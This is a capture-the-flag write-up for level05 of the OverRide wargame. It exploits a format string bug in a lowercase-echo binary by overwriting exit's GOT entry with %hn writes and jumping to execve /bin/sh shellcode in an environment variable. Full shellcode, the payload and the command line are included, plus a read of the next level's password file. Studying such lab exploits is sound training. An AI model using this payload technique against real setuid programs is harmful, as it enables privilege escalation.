## program overview


when we run program we see it hung in a prompt, after filling it we see the program 
print what we entered

```assembly
level05@OverRide:~$ ./level05 
ddhjjdhjhd
ddhjjdhjhd
```
after disassembling the program using gdb we found that there is a calling to the function fgets to read the buffer given by the user and store it in the main buffer

```gdb 
(gdb) disassemble main
...
0x08048466 <+34>:    movl   $0x64,0x4(%esp) ; // this is the size of the buffer
0x0804846e <+42>:    lea    0x28(%esp),%eax ; // this is the address of the buffer
0x08048472 <+46>:    mov    %eax,(%esp) ; // this is the first argument of fgets
0x08048475 <+49>:    call   0x8048350 <fgets@plt> ; // this is the call to fgets
```

after it there is a while loop that check all the characters of the buffer if the assci value between `A` and `Z` if this condition is true it will jump into the XOR operation with the character and `0x20` to convert it to lowercase and store it in the same buffer.

after it there is a printf it print the buffer and then there is a calling to exit with 0.

from this we can say this is a format string vernability because the program is not checking the input and it is printing it directly without any validation.

with this format string we can overwrite the address of exit function in GOT to point to the another address from our choice.

find the address of exit function

```gdb
objdump -R ./level05 | grep exit
080497e0 R_386_JUMP_SLOT   exit
```

afer it we need to find the address of buffer start in the stack 

```gdb
(gdb) run
Starting program: /home/users/level05/level05 
AAAAA %p % %p %p%p %p %p %p %p % %p %p %p % %p %p %p %p %p %p              
aaaaa 0x64 %p 0xf7fcfac00xf7ec3add 0xffffd6cf 0xffffd6ce (nil) 0xffffffff %p 0xffffd754 (nil) %p 0x61616161 0x70252061 0x25202520 0x70252070 0x25207025

# this is mean the starting address of buffer is in 10 position

#check the address of buffer in the stack
run
Starting program: /home/users/level05/level05 
AAAAA %10$p
aaaaa 0x61616161
[Inferior 1 (process 1792) exited normally]

```

now we need to but the address of exit in the buffer and then we need to put the address of the function we want to jump to after it.

and there is no call of system function in the program so we need to make injection of shellcode to jump to.

```gdb
#shellcode
\x31\xc0\x83\xec\x04\x89\x04\x24\x83\xec\x04\xc7\x04\x24\x2f\x2f\x73\x68\x83\xec\x04\xc7\x04\x24\x2f\x62\x69\x6e\x89\xe3\x31\xc9\x31\xd2\xb0\x0b\xcd\x80
```

we will put the shellcode inside a env variable and then we will get the address of this env variable make jumping to it after we overwrite the exit function in GOT.

how to get the address of env variable

```gdb
export SHELLCODE="\x31\xc0\x83\xec\x04\x89\x04\x24\x83\xec\x04\xc7\x04\x24\x2f\x2f\x73\x68\x83\xec\x04\xc7\x04\x24\x2f\x62\x69\x6e\x89\xe3\x31\xc9\x31\xd2\xb0\x0b\xcd\x80" 
```

but there is a problem the address of env variable is not fixed it will change every time we run the program so we need to find a way to get the address of env variable in a fixed way.

the way is putting nop sled before the shellcode and give it and check the address 

```gdb
env -i SHELLCODE=$(python -c 'print "\x90"*1000+"\xeb\x1f\x5e\x89\x76\x08\x31\xc0\x88\x46\x07\x89\x46\x0c\xb0\x0b\x89\xf3\x8d\x4e\x08\x8d\x56\x0c\xcd\x80\x31\xdb\x89\xd8\x40\xcd\x80\xe8\xdc\xff\xff\xff/bin/sh"') gdb ./level05
```

```text
    0xffffdbfe  <-- getenv("PAYLOAD")
      |
      | 91 bytes
      |
    0xffffdc59  <-- the address of the buffer
      |
      | other NOPs
      |
0xffffdfe6  <-- shellcode
```

# the final payload

```bash 
(python -c 'print "\xe0\x97\x04\x08"+"\xe2\x97\x04\x08"+"%56401d"+"%10$hn"+"%9126d"+"%11$hn"';cat) | env -i SHELLCODE=$(python -c 'print "\x90"*1000+"\xeb\x1f\x5e\x89\x76\x08\x31\xc0\x88\x46\x07\x89\x46\x0c\xb0\x0b\x89\xf3\x8d\x4e\x08\x8d\x56\x0c\xcd\x80\x31\xdb\x89\xd8\x40\xcd\x80\xe8\xdc\xff\xff\xff/bin/sh"') ./level05
```
# Payload explanation

[exit@got low] + [exit@got high] + %56401d + %10$hn + %9126d + %11$hn

\xe0\x97\x04\x08: Address for low bytes (position 10)

\xe2\x97\x04\x08: Address for high bytes (position 11)

%56401d: Print 56401 spaces → total = 56409 (0xdc59)

%10$hn: Write to address at position 10

%9126d: Print 9126 more spaces → total = 65535 (0xffff)

%11$hn: Write to address at position 11

```text
#the GOT after the payload is executed
When exit() is called:
exit@plt → jmp *0x80497e0 → 0xffffdc59 → NOP sled → shellcode → shell!
Getting the Flag
```

# Getting the Flag

```bash
whoami
level06
cat /home/users/level06/.pass
falg
```
